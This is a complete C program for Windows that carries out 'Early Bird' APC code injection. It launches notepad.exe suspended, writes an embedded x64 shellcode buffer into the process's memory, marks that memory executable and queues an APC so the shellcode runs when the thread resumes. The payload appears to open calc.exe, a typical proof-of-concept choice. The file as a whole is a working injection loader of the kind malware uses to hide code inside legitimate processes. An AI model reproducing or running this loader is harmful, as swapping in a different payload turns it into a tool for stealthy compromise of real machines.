/*
*  apc-earlybird.c, starting a process in a suspended state
*  cl.exe apc-earlybird.c /W0
*/
#include <windows.h>
#include <tlhelp32.h>
#include <processthreadsapi.h>
#include <stdio.h>
#include <stdbool.h>

int main()
{
	unsigned char buf[] =
		"\xfc\x48\x83\xe4\xf0\xe8\xc0\x00\x00\x00\x41\x51\x41\x50\x52"
		"\x51\x56\x48\x31\xd2\x65\x48\x8b\x52\x60\x48\x8b\x52\x18\x48"
		"\x8b\x52\x20\x48\x8b\x72\x50\x48\x0f\xb7\x4a\x4a\x4d\x31\xc9"
		"\x48\x31\xc0\xac\x3c\x61\x7c\x02\x2c\x20\x41\xc1\xc9\x0d\x41"
		"\x01\xc1\xe2\xed\x52\x41\x51\x48\x8b\x52\x20\x8b\x42\x3c\x48"
		"\x01\xd0\x8b\x80\x88\x00\x00\x00\x48\x85\xc0\x74\x67\x48\x01"
		"\xd0\x50\x8b\x48\x18\x44\x8b\x40\x20\x49\x01\xd0\xe3\x56\x48"
		"\xff\xc9\x41\x8b\x34\x88\x48\x01\xd6\x4d\x31\xc9\x48\x31\xc0"
		"\xac\x41\xc1\xc9\x0d\x41\x01\xc1\x38\xe0\x75\xf1\x4c\x03\x4c"
		"\x24\x08\x45\x39\xd1\x75\xd8\x58\x44\x8b\x40\x24\x49\x01\xd0"
		"\x66\x41\x8b\x0c\x48\x44\x8b\x40\x1c\x49\x01\xd0\x41\x8b\x04"
		"\x88\x48\x01\xd0\x41\x58\x41\x58\x5e\x59\x5a\x41\x58\x41\x59"
		"\x41\x5a\x48\x83\xec\x20\x41\x52\xff\xe0\x58\x41\x59\x5a\x48"
		"\x8b\x12\xe9\x57\xff\xff\xff\x5d\x48\xba\x01\x00\x00\x00\x00"
		"\x00\x00\x00\x48\x8d\x8d\x01\x01\x00\x00\x41\xba\x31\x8b\x6f"
		"\x87\xff\xd5\xbb\xe0\x1d\x2a\x0a\x41\xba\xa6\x95\xbd\x9d\xff"
		"\xd5\x48\x83\xc4\x28\x3c\x06\x7c\x0a\x80\xfb\xe0\x75\x05\xbb"
		"\x47\x13\x72\x6f\x6a\x00\x59\x41\x89\xda\xff\xd5\x63\x61\x6c"
		"\x63\x2e\x65\x78\x65\x00";

	HANDLE processHandle;
	HANDLE remoteThread;
	PVOID remoteBuffer;

	DWORD lpOldProtect;

	STARTUPINFOA startupInfo = { 0 };
	PROCESS_INFORMATION processInfo = { 0 };
	LPCSTR applicationPath = "C:\\Windows\\System32\\notepad.exe";

	BOOL processCreationStatus = false;
	processCreationStatus = CreateProcessA(applicationPath, NULL, NULL, NULL, false, CREATE_SUSPENDED, NULL, NULL, &startupInfo, &processInfo);

	if(processCreationStatus) {
		HANDLE processHandle = processInfo.hProcess;
		HANDLE threadHandle = processInfo.hThread;
		DWORD pid = processInfo.dwProcessId;

		printf("Created process with PID: %u\n", pid);

		// If VirtualAllocEx succeeds, the return value is the base address of the allocated region of pages.
		remoteBuffer = VirtualAllocEx(processHandle, NULL, sizeof buf, (MEM_RESERVE | MEM_COMMIT), PAGE_READWRITE);
		printf("[*] Memory allocated at: 0x%016llx\n", remoteBuffer);
		WriteProcessMemory(processHandle, remoteBuffer, buf, sizeof buf, NULL);
		printf("[*] Wrote shellcode to the process in allocated buffer.\n");
		VirtualProtectEx(processHandle, remoteBuffer, sizeof buf, PAGE_EXECUTE_READWRITE, &lpOldProtect);
		printf("[*] Updated memory segment to RWX.\n");

		printf("[*] Queueing the call to the remoteBuffer\n");
		DWORD queueAPCStatus = QueueUserAPC((PAPCFUNC)remoteBuffer, threadHandle, (ULONG_PTR)remoteBuffer);
		if (queueAPCStatus == 0) {
			printf("ERROR: Failed to queue the call to the remoteBuffer\n");
			return -1;
		}

		DWORD resumeCount = ResumeThread(threadHandle);
		if (resumeCount == (DWORD)-1) {
			printf("ERROR: Failed to resume the thread.\n");
			// Handle this error appropriately
			CloseHandle(threadHandle);
			return -1;
		}

		DWORD waitStatus = WaitForSingleObject(processHandle, INFINITE);
		if (waitStatus == WAIT_FAILED) {
			printf("ERROR: WaitForSingleObject failed.\n");
			// Handle this error appropriately.
			VirtualFreeEx(processHandle, remoteBuffer, 0, MEM_RELEASE);
			CloseHandle(threadHandle);
			CloseHandle(processHandle);
			return -1;
		}

		// Clean up resources if all operations were successful
		VirtualFreeEx(processHandle, remoteBuffer, 0, MEM_RELEASE);
		CloseHandle(threadHandle);
		CloseHandle(processHandle);
	} else {
		printf("Unable to create process: %s\n", applicationPath);
		return -1;
	}
	
	return 0;
}
